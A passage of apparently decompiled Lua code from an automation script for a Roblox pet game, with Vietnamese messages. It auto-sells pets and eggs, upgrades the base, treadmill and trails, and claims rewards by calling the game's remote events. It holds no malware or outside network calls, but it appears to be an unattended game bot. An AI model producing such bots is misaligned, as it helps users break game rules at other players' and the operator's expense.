	if tbl.KeepMutated and tbl14.Mutations(record.Mutations) ~= "" then
		return false
	end

	if tbl.KeepAura and tbl14.Aura(record) then
		return false
	end

	if tbl.KeepHalloween and tbl14.Halloween(record.AssetCategory) then
		return false
	end

	if tbl14.Kept(record, arg.Uid) then
		return false
	end

	if arg3 > 0 and arg.Income >= arg3 then
		return false
	end

	return tbl14.Within(arg.Rarity, nil, tbl.EggSellMaxRarity)
end

tbl15.Plan = function(arg, arg2)
	local v = tbl5.Get()
	local v2 = tbl14.Equipped(v)
	local v3 = tbl4.Parse(tbl.SellMinValue)
	local keep

	if tbl.AutoPlace then
		keep = tbl13.Plan().Keep or {}
	else
		keep = {}
	end

	local tbl26 = { Pets = {}, Eggs = {} }
	local v4 = ipairs
	local v5, v6, v7, v8, v9, v10, tbl27

	if arg then
		local v11 = v
		v5 = v2
		v6 = v3
		v7 = keep
		v8 = tbl26
		v9 = v4
		v10 = v11
		tbl27 = tbl14.Ranked(v10) or {}
	else
		local v11 = v
		v5 = v2
		v6 = v3
		v7 = keep
		v8 = tbl26
		v9 = v4
		v10 = v11
		tbl27 = {}
	end

	local v11, v12, v13 = v9(tbl27)
	local v14 = v5
	local v15 = v6
	local v16 = v7
	local v17 = v8
	local v18 = v10
	local v19 = v14
	local v20 = v15
	local v21 = v16
	local v22 = v17

	for k, v23 in v11, v12, v13 do
		if tbl15.PetSellable(v23, k, v19, v20) then
			table.insert(v22.Pets, v23.Uid)
		end
	end

	local v23 = v20
	local v24 = v21
	local v25 = v22
	local v26 = ipairs
	local v27, v28, v29, v30, tbl28

	if arg2 then
		local v31 = tbl13.Eggs(v18)

		if v31 then
			v27 = v23
			v28 = v24
			v29 = v25
			v30 = v26
			tbl28 = v31
		else
			v27 = v23
			v28 = v24
			v29 = v25
			v30 = v26
			tbl28 = {}
		end
	else
		v27 = v23
		v28 = v24
		v29 = v25
		v30 = v26
		tbl28 = {}
	end

	for _, v31 in v30(tbl28) do
		if tbl15.EggSellable(v31, v28, v27) then
			table.insert(v29.Eggs, v31.Uid)
		end
	end

	return v29
end

tbl15.Sell = function(arg)
	local n = #arg.Pets + #arg.Eggs
	if n == 0 then
		return 0
	end
	local v = tbl5.Money()
	local n2 = 0
	local n3 = 0

	while true do
		if n2 < #arg.Pets or n3 < #arg.Eggs then
			local n4 = math.min(n2 + 40, #arg.Pets)
			local n5 = math.min(n3 + 40, #arg.Eggs)

			if
				tbl3.Fire("RE/PetSatchel/SellSelection", {
					Assets = table.move(arg.Pets, n2 + 1, n4, 1, {}),
					Eggs = table.move(arg.Eggs, n3 + 1, n5, 1, {}),
				})
			then
				n2 = n4
				n3 = n5
				task.wait(0.3)
				continue
			end

			tbl15.Note = "Không gửi được lệnh bán, thử lại sau"
			return 0
		end

		break
	end

	for _, pet in ipairs(arg.Pets) do
		tbl15.Sent[pet] = os.clock()
	end

	for _, egg in ipairs(arg.Eggs) do
		tbl15.Sent[egg] = os.clock()
	end

	task.wait(0.7)
	tbl5.Cache = nil
	tbl13.Cached = nil
	local v2 = tbl5.Get()
	local n4 = n - tbl15.Left(arg.Pets, v2.Inventory) - tbl15.Left(arg.Eggs, v2.EggInventory)
	local n5 = math.max(tbl5.Money() - v, 0)
	if n4 <= 0 then
		tbl15.Note = "Game chưa nhận lệnh bán " .. n .. " món, thử lại sau 15s"
		return 0
	end
	tbl2.Count("Sold", n4)
	tbl15.Note = "Đã bán " .. n4 .. "/" .. n .. " món (+$" .. tbl4.Format(n5) .. ")"
	tbl2.Say(tbl15.Note)
	return n4
end

tbl15.Left = function(arg, arg2)
	local n = 0

	for _, v in ipairs(arg) do
		if type(arg2) == "table" and arg2[v] ~= nil then
			n += 1
		end
	end

	return n
end

tbl15.Rarities = function()
	return tbl14.RarityList()
end

tbl15.PullGameSell = function()
	local FetchAutoSell, v, v2 = tbl3.Invoke("RF/Haul/FetchAutoSell", 6)
	local v3

	if type(v) == "table" then
		local v4 = v
		v3 = v2
		v3 = v4 or v3
	else
		v3 = v2
	end

	if not FetchAutoSell then
		return nil
	end

	local v4 = v3

	if type(v4) ~= "table" then
		return nil
	end

	local v5, v6, v7 = pairs(v4)
	local tbl26 = {}

	for k, v8 in v5, v6, v7 do
		if v8 == true then
			table.insert(tbl26, tostring(k))
		elseif type(k) == "number" then
			if type(v8) == "string" then
				table.insert(tbl26, v8)
			end
		end
	end

	table.sort(tbl26)
	return tbl26
end

tbl15.SyncGameSell = function()
	local v = tbl15.PullGameSell()
	local n = 2
	local n2 = 1
	local n3 = 0 + n2

	while not v do
		task.wait(3)
		v = tbl15.PullGameSell()
		if n3 + n2 <= n then
			n3 += n2
			continue
		end
		break
	end

	if v then
		if #v > 0 then
			tbl.GameAutoSellRarities = v
			tbl.GameAutoSell = true
			local gameAutoSell = tbl25.Elements and tbl25.Elements.GameAutoSell
			local gameAutoSellRarities = tbl25.Elements and tbl25.Elements.GameAutoSellRarities
			local v2

			if gameAutoSell then
				pcall(gameAutoSell.Set, true)

				if gameAutoSellRarities then
					v2 = gameAutoSellRarities
					pcall(v2.Set, v)
				end
			else
				v2 = gameAutoSellRarities

				if v2 then
					pcall(v2.Set, v)
				end
			end

			task.wait(0.5)
			tbl.GameAutoSellRarities = v
			tbl.GameAutoSell = true
			tbl15.GameNote = "Game đang tự bán " .. #v .. " bậc hiếm"
		end
	else
		tbl15.GameNote = "Không đọc được tự bán của game"
	end

	tbl15.Ready = true

	if v and #v > 0 then
		return
	end

	if tbl.GameAutoSell then
		if next(tbl.GameAutoSellRarities or {}) == nil then
			return
		end
		tbl15.PushGameSell()
		return
	end
end

tbl15.PushGameSell = function()
	if tbl15.Ready then
		local tbl26 = {}
		local v = pairs
		local gameAutoSellRarities

		if tbl.GameAutoSell then
			if type(tbl.GameAutoSellRarities) == "table" then
				gameAutoSellRarities = tbl.GameAutoSellRarities or {}
			else
				gameAutoSellRarities = {}
			end
		else
			gameAutoSellRarities = {}
		end

		for k, gameAutoSellRarity in v(gameAutoSellRarities) do
			if type(k) == "number" then
				tbl26[tostring(gameAutoSellRarity)] = true
			elseif gameAutoSellRarity == true then
				tbl26[tostring(k)] = true
			end
		end

		local WriteAutoSell, v2, v3 = tbl3.Invoke("RF/Haul/WriteAutoSell", 6, tbl26)
		local v4, flag

		if WriteAutoSell then
			v4 = v3
			flag = v2 ~= false
		else
			local v5 = WriteAutoSell
			v4 = v3
			flag = v5
		end

		local v5, v6, v7 = pairs(tbl26)
		local v8 = v2
		local v9 = flag
		local n = 0

		for k in v5, v6, v7 do
			n += 1
		end

		local v10 = tbl15
		local v11, v12, gameNote

		if v9 then
			v11 = v9
			local v13 = n
			local v14 = v10

			if v13 > 0 then
				local str = "Game tự bán " .. v13 .. " bậc hiếm"
				v12 = v14
				gameNote = str
			else
				v12 = v14
				gameNote = "Đã tắt tự bán của game"
			end
		else
			local v13 = v10
			local v14 = tostring
			local v15, v16, v17

			if v4 then
				v8 = v4
				v15 = v9
				v16 = v13
				v17 = v14
			else
				v15 = v9
				v16 = v13
				v17 = v14
			end

			local str = "Game chưa nhận: " .. v17(v8)
			v11 = v15
			v12 = v16
			gameNote = str
		end

		v12.GameNote = gameNote
		local notify = tbl2.Notify
		local gameNote2 = tbl15.GameNote
		local v13, v14, str

		if v11 then
			v13 = notify
			v14 = gameNote2
			str = "Green"
		else
			v13 = notify
			v14 = gameNote2
			str = "Red"
		end

		v13("Tự bán của game", v14, "shopping-cart", str)
		return
	end
end

tbl15.Everything = function()
	if os.clock() - (tbl15.ConfirmAt or -math.huge) > 6 then
		tbl15.ConfirmAt = os.clock()
		tbl2.Notify("Bán sạch thú", "Bấm lần nữa trong 6 giây để xác nhận", "shopping-cart", "Red")
		return
	end

	tbl15.ConfirmAt = nil
	tbl3.Fire("RE/PetSatchel/SellEveryPet")
	task.wait(0.5)
	tbl5.Cache = nil
	tbl2.Notify(
		"Bán sạch thú",
		"Đã gửi lệnh bán mọi thú không được bảo vệ",
		"shopping-cart",
		"Green"
	)
end

tbl15.Full = function()
	local v = tbl5.Get()
	local Eggs = tbl4.Require("Shared.Types.Eggs")
	local v2 = pairs
	local v3, v4, eggInventory

	if type(v.EggInventory) == "table" then
		local v5 = v2
		local v6 = v
		local v7 = Eggs
		v3 = v5
		v4 = v7
		eggInventory = v6.EggInventory or {}
	else
		v4 = Eggs
		v3 = v2
		eggInventory = {}
	end

	local v5, v6, v7 = v3(eggInventory)
	local n = 0

	for k in v5, v6, v7 do
		n += 1
	end

	local v8, n2

	if type(v4) == "table" then
		local num = tonumber(v4.MAX_INVENTORY)

		if num then
			v8 = n
			n2 = num
		else
			v8 = n
			n2 = 115
		end
	else
		v8 = n
		n2 = 115
		return v8 >= n2 - 2
	end

	return v8 >= n2 - 2
end

tbl15.Auto = function()
	local sellWhenFull = tbl.SellWhenFull and tbl15.Full()
	local v = tbl15.Plan(tbl.AutoSellPets, tbl.AutoSellEggs or sellWhenFull)
	tbl15.Stuck = sellWhenFull and #v.Eggs == 0

	if #v.Pets + #v.Eggs == 0 then
		if not sellWhenFull then
			return
		end

		tbl15.Note = "Túi trứng đầy nhưng mọi trứng đều thuộc diện giữ lại"
		return
	end

	tbl15.Sell(v)
end

tbl15.Manual = function()
	return tbl.AutoSellPets or not tbl.AutoSellEggs, tbl.AutoSellEggs or not tbl.AutoSellPets
end

tbl15.Now = function()
	local v = tbl15.Plan(tbl15.Manual())

	if #v.Pets + #v.Eggs == 0 then
		tbl15.Note = "Không có gì để bán theo luật hiện tại"
		tbl2.Notify("Bán", tbl15.Note, "shopping-cart", "Gray")
		return
	end

	tbl15.Sell(v)
	tbl2.Notify("Bán", tbl15.Note, "shopping-cart", "Green")
end

tbl16.Note = function(arg, arg2)
	if tbl16.Notes[arg] == arg2 then
		return
	end
	tbl16.Notes[arg] = arg2
	tbl2.Log("INFO", arg .. ": " .. arg2)
end

tbl16.Collect = function()
	local FetchSummary, v = tbl3.Invoke("RF/AwayEarnings/FetchSummary", 5)
	local n

	if FetchSummary then
		local v2 = v

		if type(v2) == "table" then
			n = tonumber(v2.ClaimableAmount) or 0
		else
			n = 0
		end
	else
		n = 0
	end

	if n <= 0 then
		tbl16.Note("Offline", "Không có tiền offline")
		return
	end
	local AskCollect, v2 = tbl3.Invoke("RF/AwayEarnings/AskCollect", 5, { Kind = "Claim" })

	if not (AskCollect and v2 ~= false) then
		return tbl16.Note("Offline", "Chưa nhận được tiền offline")
	end

	tbl2.Count("Offline", n)
	tbl16.Note("Offline", "Đã nhận $" .. tbl4.Format(n) .. " tiền offline")
	return
end

tbl16.Base = function()
	local n = tonumber(tbl5.Get().BaseUpgradeLevel) or 0
	local Bases = tbl4.Require("Data.Bases")
	local flag = type(Bases) == "table"
	local bases

	if flag then
		bases = Bases.BASES or Bases.Directory
	else
		bases = flag
	end

	local flag2 = type(bases) == "table" and bases[n + 1]
	local v

	if type(bases) == "table" then
		v = flag2
		if not v then
			return tbl16.Note("Base", "Nhà đã tối đa (cấp " .. n .. ")")
		end
	else
		v = flag2
	end

	local flag3 = type(v) == "table"
	local v2

	if flag3 then
		local v3 = tonumber
		local cost = v.Cost
		local v4, v5

		if cost then
			v4 = v3
			v5 = cost
		else
			local price = v.Price
			v4 = v3
			v5 = price
		end

		v2 = v4(v5)
	else
		v2 = flag3
	end

	local n2 = tbl5.Money() - tbl4.Parse(tbl.KeepMoney)

	if v2 then
		if n2 < v2 then
			return tbl16.Note(
				"Base",
				"Nhà cấp " .. n + 1 .. " cần $" .. tbl4.Format(v2) .. ", thiếu $" .. tbl4.Format(v2 - n2)
			)
		end
	elseif n2 <= 0 then
		return tbl16.Note("Base", "Đang giữ tiền, chưa nâng nhà")
	end

	tbl3.Fire("RE/Homestead/AskBaseTierRaise")
	task.wait(1)
	tbl5.Cache = nil
	if (tonumber(tbl5.Get().BaseUpgradeLevel) or 0) <= n then
		return tbl16.Note("Base", "Chưa nâng được nhà")
	end
	tbl13.Learned = nil
	tbl13.Cached = nil
	tbl2.Count("Upgrades")
	tbl16.Note("Base", "Đã nâng nhà lên cấp " .. n + 1)
	tbl2.Notify("Nâng cấp", "Nhà lên cấp " .. n + 1, "house", "Green")
end

tbl16.Treadmill = function()
	local n = tonumber(tbl5.Get().TreadmillUpgradeLevel) or 1
	if n >= tbl.TreadmillTarget then
		return tbl16.Note("Treadmill", "Máy chạy đã đạt cấp " .. n)
	end
	local Treadmills = tbl4.Require("Data.Treadmills")

	local ok, result = pcall(function()
		return Treadmills.GetByUpgradeLevel(n + 1)
	end)

	local v, flag

	if ok then
		v = result
		flag = type(v) == "table"
	else
		local v2 = ok
		v = result
		flag = v2
	end

	local id

	if flag then
		id = v._id or tbl16.Mills[n]
	else
		id = tbl16.Mills[n]
	end

	if not id then
		return tbl16.Note("Treadmill", "Máy chạy đã tối đa")
	end

	local v2

	if flag then
		local v3 = id
		local num = tonumber(v.Price)
		v2 = v3
		flag = num
	else
		v2 = id
	end

	local n2 = tbl5.Money() - tbl4.Parse(tbl.KeepMoney)

	if flag then
		if n2 < flag then
			return tbl16.Note(
				"Treadmill",
				"Máy chạy cấp "
					.. n + 1
					.. " cần $"
					.. tbl4.Format(flag)
					.. ", thiếu $"
					.. tbl4.Format(flag - n2)
			)
		end
	elseif n2 <= 0 then
		return tbl16.Note("Treadmill", "Đang giữ tiền, chưa nâng máy chạy")
	end

	local AskTierRaise, v3, v4 = tbl3.Invoke("RF/Treadmill/AskTierRaise", 5, v2)
	local v5, v6

	if AskTierRaise then
		v5 = v4
		v6 = v3

		if v6 ~= false then
			task.wait(1)
			tbl5.Cache = nil

			if (tonumber(tbl5.Get().TreadmillUpgradeLevel) or 1) <= n then
				local note = tbl16.Note
				local v7 = tostring
				local v8 = v5
				local v9, v10, v11

				if v8 then
					v9 = note
					v10 = v7
					v11 = v8
				else
					local v12 = v6
					v9 = note
					v10 = v7
					v11 = v12
				end

				return v9("Treadmill", "Game chưa nhận nâng máy chạy: " .. v10(v11))
			end

			tbl2.Count("Upgrades")
			tbl16.Note("Treadmill", "Đã nâng máy chạy lên cấp " .. n + 1)
			return
		end
	else
		v5 = v4
		v6 = v3
	end

	local note = tbl16.Note
	local v7 = tostring
	local v8 = v5
	local v9, v10, v11

	if v8 then
		v9 = note
		v10 = v7
		v11 = v8
	else
		local v12 = v6
		v9 = note
		v10 = v7
		v11 = v12
	end

	return v9("Treadmill", "Chưa nâng được máy chạy: " .. v10(v11))
end

tbl16.Trail = function()
	local Trails = tbl4.Require("Data.Trails")
	local flag = type(Trails) == "table"

	if flag then
		Trails = Trails.Directory or Trails
	else
		Trails = flag
	end

	if type(Trails) ~= "table" then
		return tbl16.Note("Trail", "Không đọc được danh sách vệt")
	end

	local v = tbl5.Get()
	local trailInventory

	if type(v.TrailInventory) == "table" then
		trailInventory = v.TrailInventory or {}
	else
		trailInventory = {}
	end

	local n = tbl5.Money() - tbl4.Parse(tbl.KeepMoney)
	local n2 = 0
	local v2 = nil
	local n3 = 0
	local v3 = nil
	local n4 = 0

	for k, Trail in pairs(Trails) do
		local flag2 = type(Trail) == "table"
		local num, v6, v7, v8, v9

		if flag2 then
			num = tonumber(Trail.SpeedMultiplier)
		else
			num = flag2
		end

		if not num then
			num = 0
		end

		local flag3 = type(Trail) == "table"
		local num2, v10, v11, v12, v13

		if flag3 then
			num2 = tonumber(Trail.Price)
		else
			num2 = flag3
		end

		local v14, v15, v16, v17, v18, v19

		if trailInventory[k] then
			if num > n4 then
				v14 = num
				v15 = k
			else
				v14 = n4
				v15 = v3
			end
		else
			v14 = n4
			v15 = v3
		end

		if trailInventory[k] then
			local v20 = v14
			local v21 = v15

			v3 = v21
			n4 = v20
		elseif num2 then
			if num2 <= n then
				if num > n3 then
					local v20 = v14
					local v21 = v15
					local v22 = num2

					n2 = v22
					v2 = k
					n3 = num
					v3 = v21
					n4 = v20
				else
					local v20 = v14
					local v21 = v15

					v3 = v21
					n4 = v20
				end
			else
				local v20 = v14
				local v21 = v15

				v3 = v21
				n4 = v20
			end
		else
			local v20 = v14
			local v21 = v15

			v3 = v21
			n4 = v20
		end
	end

	local v6, v7

	if v2 then
		if n3 > n4 then
			local AskPurchase, v8, v9 = tbl3.Invoke("RF/Trailwear/AskPurchase", 5, v2)
			local v10, v11, note, str, v12, v13, v14, v15

			if AskPurchase then
				v10 = v8
				v11 = v9

				if v10 == false then
					note = tbl16.Note
					str = tostring(v2)
					v12 = tostring

					if v11 then
						v10 = v11
						v13 = note
						v14 = str
						v15 = v12
					else
						v13 = note
						v14 = str
						v15 = v12
					end

					v13("Trail", "Chưa mua được " .. v14 .. ": " .. v15(v10))
					v6 = n4
					v7 = v3
				else
					tbl2.Count("Upgrades")
					tbl16.Note("Trail", "Đã mua " .. tostring(v2) .. " x" .. n3 .. " ($" .. tbl4.Format(n2) .. ")")
					v6 = n3
					v7 = v2
				end
			else
				v10 = v8
				v11 = v9
				note = tbl16.Note
				str = tostring(v2)
				v12 = tostring

				if v11 then
					v10 = v11
					v13 = note
					v14 = str
					v15 = v12
				else
					v13 = note
					v14 = str
					v15 = v12
				end

				v13("Trail", "Chưa mua được " .. v14 .. ": " .. v15(v10))
				v6 = n4
				v7 = v3
			end
		else
			v6 = n4
			v7 = v3
		end
	else
		v6 = n4
		v7 = v3
	end

	if not v7 then
		return tbl16.Note("Trail", "Chưa đủ tiền mua vệt")
	end

	if v7 == v.EquippedTrail then
		return
	end
	tbl3.Invoke("RF/Trailwear/AskChoose", 5, v7)
	tbl16.Note("Trail", "Đang dùng " .. tostring(v7) .. " x" .. v6)
	return
end

tbl16.Index = function()
	local index = tbl5.Get().Index
	local v = pairs
	local v2, tbl26

	if type(index) == "table" then
		local v3 = index
		v2 = v
		tbl26 = v3 or {}
	else
		v2 = v
		tbl26 = {}
	end

	local v3, v4, v5 = v2(tbl26)
	local indexSeen = 0

	for _, v6 in v3, v4, v5 do
		if type(v6) == "table" then
			for k in pairs(v6) do
				indexSeen += 1
			end
		else
			indexSeen += 1
		end
	end

	if indexSeen == tbl16.IndexSeen then
		local indexAt = tbl16.IndexAt
		if os.clock() - indexAt < 600 then
			return
		end
	end

	tbl16.IndexSeen = indexSeen
	tbl16.IndexAt = os.clock()
	local AskRedeemAll, v6, v7 = tbl3.Invoke("RF/Codex/AskRedeemAll", 8)
	local note = tbl16.Note
	local v8, v9, str, v10, v11, v12, str2

	if AskRedeemAll then
		local v13 = v6
		v8 = v7
		local v14 = note

		if v13 then
			local str3 = "Đã nhận thưởng sổ thú (" .. indexSeen .. " mục)"
			v9 = v14
			str = str3
		else
			v9 = v14
			v10 = tostring

			if v8 then
				v11 = v8
				v12 = v10
				str2 = v11
			else
				v12 = v10
				str2 = "chưa có thưởng"
			end

			str = "Sổ thú: " .. v12(str2)
		end
	else
		v9 = note
		v8 = v7
		v10 = tostring

		if v8 then
			v11 = v8
			v12 = v10
			str2 = v11
		else
			v12 = v10
			str2 = "chưa có thưởng"
		end

		str = "Sổ thú: " .. v12(str2)
	end

	v9("Index", str)
end

tbl16.LimitedClaim = function()
	local v, v2, v3 = ipairs(tbl16.Limited)

	for _, v6 in v, v2, v3 do
		if not tbl16.LimitedDone[v6] and tbl.AutoLimited then
			local AskRedeemLimitedEgg, v7, v8 = tbl3.Invoke("RF/Codex/AskRedeemLimitedEgg", 5, v6)
			local v9 = string.lower(tostring(v8))
			local v10, v11, v12, v13, v14, v15

			if AskRedeemLimitedEgg then
				v10 = v9
				v11 = v7
			else
				v10 = v9
				v11 = AskRedeemLimitedEgg
			end

			if v11 then
				tbl16.LimitedDone[v6] = true
				tbl2.Count("Rewards")
				tbl16.Note("Limited", "Đã nhận thưởng " .. v6)
			else
				if v10:find("already", 1, true) then
					tbl16.LimitedDone[v6] = true
				elseif v10:find("claimed", 1, true) then
					tbl16.LimitedDone[v6] = true
				end
			end

			task.wait(0.3)
		end
	end
end

tbl16.Group = function()
	if tbl5.Get().ClaimedGroupReward == true then
		return tbl16.Note("Group", "Đã nhận quà nhóm")
	end
	local Constants = tbl4.Require("Shared.Globals.Constants")
	local num = type(Constants) == "table" and tonumber(Constants.GROUP_ID)
	if not num then
		return tbl16.Note("Group", "Không tìm thấy nhóm game")
	end

	local ok, result = pcall(function()
		return Players.LocalPlayer:IsInGroup(num)
	end)

	if not (ok and result) then
		return tbl16.Note("Group", "Bạn chưa vào nhóm game")
	end

	local RedeemPerk, v, v2 = tbl3.Invoke("RF/GroupPerk/RedeemPerk", 8, true)
	local v3

	if RedeemPerk then
		v3 = v2

		if v then
			tbl2.Count("Rewards")
			tbl16.Note("Group", "Đã nhận quà nhóm")
			return
		end
	else
		v3 = v2
	end

	local note = tbl16.Note
	local v4 = tostring
	local v5 = v3
	local v6, v7, v8

	if v5 then
		v6 = note
		v7 = v4
		v8 = v5
	else
		local v9 = v
		v6 = note
		v7 = v4
		v8 = v9
	end

	return v6("Group", "Chưa nhận được quà nhóm: " .. v7(v8))
end

tbl16.Milestone = function(arg, arg2, arg3)
	local milestones = type(arg) == "table" and type(arg.Milestones) == "table" and arg.Milestones

	if milestones then
		local v, v2, v3 = pairs(milestones)

		for _, v6 in v, v2, v3 do
			local ok, result = pcall(arg.GetMilestoneKills, v6)
			local v7, v8, v9, v10, num

			if ok then
				num = tonumber(result)
			else
				num = ok
			end

			num = num or tonumber(v6.Kills)

			if not num then
				num = math.huge
			end

			if v6.Id then
				if arg2 >= num then
					if arg3[v6.Id] then
						continue
					end

					if table.find(arg3, v6.Id) then
						continue
					end
					return v6.Id
				end

				continue
			end
		end

		return nil
	end

	for _, milestoneId in ipairs(tbl16.MilestoneIds) do
		if arg2 >= tonumber(milestoneId:match("%d+")) then
			if arg3[milestoneId] then
				continue
			end

			if table.find(arg3, milestoneId) then
				continue
			end
			return milestoneId
		end
	end

	return nil
end

tbl16.Mastery = function()
	local bossMastery = tbl5.Get().BossMastery

	if type(bossMastery) == "table" then
		local BossMastery = tbl4.Require("Data.BossMastery")
		local n = tonumber(bossMastery.Mastery) or 0
		local claimedMilestoneIds

		if type(bossMastery.ClaimedMilestoneIds) == "table" then
			claimedMilestoneIds = bossMastery.ClaimedMilestoneIds or {}
		else
			claimedMilestoneIds = {}
		end

		local v = tbl16.Milestone(BossMastery, n, claimedMilestoneIds)
		local infiniteMilestoneId, AskClaimMilestone, v2, v3, v4, note, str, v5, v6, v7, v8, v9

		if v then
			infiniteMilestoneId = v
			AskClaimMilestone, v2, v3 = tbl3.Invoke("RF/BossMastery/AskClaimMilestone", 5, infiniteMilestoneId)

			if AskClaimMilestone then
				v4 = v3

				if v2 ~= false then
					tbl2.Count("Rewards")
					tbl16.Note("Mastery", "Đã nhận mốc " .. tostring(infiniteMilestoneId))
					return
				end
			else
				v4 = v3
			end

			note = tbl16.Note
			str = tostring(infiniteMilestoneId)
			v5 = tostring

			if v4 then
				v6 = v4
				v7 = note
				v8 = str
				v9 = v5
			else
				v6 = v2
				v7 = note
				v8 = str
				v9 = v5
			end

			return v7("Mastery", "Chưa nhận mốc " .. v8 .. ": " .. v9(v6))
		end

		local ok, result = pcall(function()
			return BossMastery.ClaimableInfiniteCount(bossMastery)
		end)

		if not (ok and not ((tonumber(result) or 0) <= 0)) then
			return tbl16.Note("Mastery", "Boss Mastery " .. n .. ", chưa có mốc mới")
		end

		infiniteMilestoneId = BossMastery.InfiniteMilestoneId

		if infiniteMilestoneId then
			AskClaimMilestone, v2, v3 = tbl3.Invoke("RF/BossMastery/AskClaimMilestone", 5, infiniteMilestoneId)

			if AskClaimMilestone then
				v4 = v3

				if v2 ~= false then
					tbl2.Count("Rewards")
					tbl16.Note("Mastery", "Đã nhận mốc " .. tostring(infiniteMilestoneId))
					return
				end
			else
				v4 = v3
			end

			note = tbl16.Note
			str = tostring(infiniteMilestoneId)
			v5 = tostring

			if v4 then
				v6 = v4
				v7 = note
				v8 = str
				v9 = v5
			else
				v6 = v2
				v7 = note
				v8 = str
				v9 = v5
			end

			return v7("Mastery", "Chưa nhận mốc " .. v8 .. ": " .. v9(v6))
		end

		infiniteMilestoneId = "Infinite"
		AskClaimMilestone, v2, v3 = tbl3.Invoke("RF/BossMastery/AskClaimMilestone", 5, infiniteMilestoneId)

		if AskClaimMilestone then
			v4 = v3

			if v2 ~= false then
				tbl2.Count("Rewards")
				tbl16.Note("Mastery", "Đã nhận mốc " .. tostring(infiniteMilestoneId))
				return
			end
		else
			v4 = v3
		end

		note = tbl16.Note
		str = tostring(infiniteMilestoneId)
		v5 = tostring

		if v4 then
			v6 = v4
			v7 = note
			v8 = str
			v9 = v5
		else
			v6 = v2
			v7 = note
			v8 = str
			v9 = v5
		end

		return v7("Mastery", "Chưa nhận mốc " .. v8 .. ": " .. v9(v6))
	end
end

tbl16.Price = function(arg)
	local BossMasteryFlags = tbl4.Flag("BossMasteryFlags", "ShopPriceOverrides", {})

	if type(BossMasteryFlags) == "table" and tonumber(BossMasteryFlags[arg]) then
		return tonumber(BossMasteryFlags[arg])
	end

	local BossMastery = tbl4.Require("Data.BossMastery")

	local ok, result = pcall(function()
		return BossMastery.GetShopProducts()
	end)

	local v = pairs
	local v2, tbl26

	if ok then
		local v3 = result
		local v4 = v

		if type(v3) == "table" then
			if v3 then
				local v5 = v3
				v2 = v4
				tbl26 = v5
			else
				v2 = v4
				tbl26 = {}
			end
		else
			v2 = v4
			tbl26 = {}
		end
	else
		v2 = v
		tbl26 = {}
	end

	local v3, v4, v5 = v2(tbl26)

	for _, v8 in v3, v4, v5 do
		if type(v8) == "table" and v8.Id == arg then
			local v9 = tonumber
			local price = v8.Price
			local v10, cost, v11, v12, v13, v14

			if price then
				v10 = v9
				cost = price
			else
				v10 = v9

				cost = v8.Cost
			end

			if v10(cost) then
				return tonumber(v8.Price or v8.Cost)
			end
		end
	end

	return tbl16.Shop[arg].Price
end

tbl16.Buyable = function(arg, arg2)
	local v = tbl16.Shop[arg]

	if not v then
		return false
	end

	if arg2 < tbl16.Price(arg) then
		return false
	end
	local last

	if v.Flag then
		last = tonumber(tbl4.Flag("BossMasteryFlags", v.Flag, v.Last)) or v.Last
	else
		last = v.Last
	end

	return os.clock() - (tbl16.Bought[arg] or -math.huge) >= math.max(last, 20)
end

tbl16.BossShop = function()
	local n = tonumber(tbl5.Get().BossTokens) or 0

	for _, bossShopItem in ipairs(tbl.BossShopItems) do
		if tbl16.Buyable(bossShopItem, n) then
			local AskBuyShopItem, v, v2 = tbl3.Invoke("RF/BossMastery/AskBuyShopItem", 5, bossShopItem)
			tbl16.Bought[bossShopItem] = os.clock()
			local v3, note, v4, v5, v6, v7, v8, v9

			if AskBuyShopItem then
				v3 = v2

				if v == false then
					note = tbl16.Note
					v4 = tostring
					v5 = v3

					if v5 then
						v6 = note
						v7 = v4
						v8 = v5
					else
						v9 = v
						v6 = note
						v7 = v4
						v8 = v9
					end

					v6("Shop", "Chưa mua được " .. bossShopItem .. ": " .. v7(v8))
				else
					tbl2.Count("Bought")
					tbl16.Note("Shop", "Đã mua " .. bossShopItem)
				end
			else
				v3 = v2
				note = tbl16.Note
				v4 = tostring
				v5 = v3

				if v5 then
					v6 = note
					v7 = v4
					v8 = v5
				else
					v9 = v
					v6 = note
					v7 = v4
					v8 = v9
				end

				v6("Shop", "Chưa mua được " .. bossShopItem .. ": " .. v7(v8))
			end

			return
		end
	end
end

tbl16.SetLuck = function(arg, arg2)
	local flag

	if type(arg2) == "table" then
		flag = arg2 or type(arg) == "table" and arg
	else
		flag = type(arg) == "table" and arg
	end

	if flag then
		local v = tbl16
		local num = tonumber(flag.Multiplier)
		local v2, luck

		if num then
			v2 = v
			luck = num
		else
			v2 = v
			luck = tbl16.Luck
		end

		v2.Luck = luck
		return
	end
end

tbl16.FetchLuck = function()
	local FetchState, v, v2 = tbl3.Invoke("RF/LuckWindow/FetchState", 5)
	if FetchState then
		tbl16.SetLuck(v, v2)
		return
	end
end

tbl3.On("RE/LuckWindow/StateRefreshed", tbl16.SetLuck)

tbl16.Stats = function()
	local v = tbl5.Get()
	local bossMastery

	if type(v.BossMastery) == "table" then
		bossMastery = v.BossMastery or {}
	else
		bossMastery = {}
	end

	local stats = tbl2.Stats
	local format = string.format
	local v2 = tbl4.Format(tbl5.Money())
	local v3 = tbl4.Format(tbl5.Stat("Money/s"))
	local v4 = tbl4.Format(tbl5.Stat("Speed"))
	local str = tostring(v.BaseUpgradeLevel or "?")
	local str2 = tostring(v.TreadmillUpgradeLevel or "?")
	local str3 = tostring(v.EquippedTrail or "-")
	local v5 = tostring
	local mastery = bossMastery.Mastery
	local v6, n

	if mastery then
		v6 = v5
		n = mastery
	else
		v6 = v5
		n = 0
	end

	return format(
		[[Tiền $%s · $%s/s · Tốc độ %s
Nhà cấp %s · Máy chạy cấp %s · Vệt %s
Boss Mastery %s · Token %s · May mắn x%s
Đặt %d · Nở %d · Bán %d · Ghép %d · Đột biến %d · Nâng %d]],
		v2,
		v3,
		v4,
		str,
		str2,
		str3,
		v6(n),
		tbl4.Format(tonumber(v.BossTokens) or 0),
		tostring(tbl16.Luck),
		stats.Placed or 0,
		stats.Hatched or 0,
		stats.Sold or 0,
		stats.Fused or 0,
		stats.Mutated or 0,
		stats.Upgrades or 0
	)
end

tbl16.NoteText = function()
	local tbl26 = {}

	for _, v in ipairs({ "Offline", "Base", "Treadmill", "Trail", "Index", "Limited", "Group", "Mastery", "Shop" }) do
		if tbl16.Notes[v] then
			table.insert(tbl26, tbl16.Notes[v])
		end
	end

	local str

	if #tbl26 > 0 then
		str = table.concat(tbl26, "\n") or "Đang chờ"
	else
		str = "Đang chờ"
		return str
	end

	return str
end

tbl13.Status = function()
	local v = tbl13.Plan()
	local str = string.format(
		"Đã đặt %d/%d · Chờ đặt %d · Sẵn nở %d · Túi %d/%d\n%s",
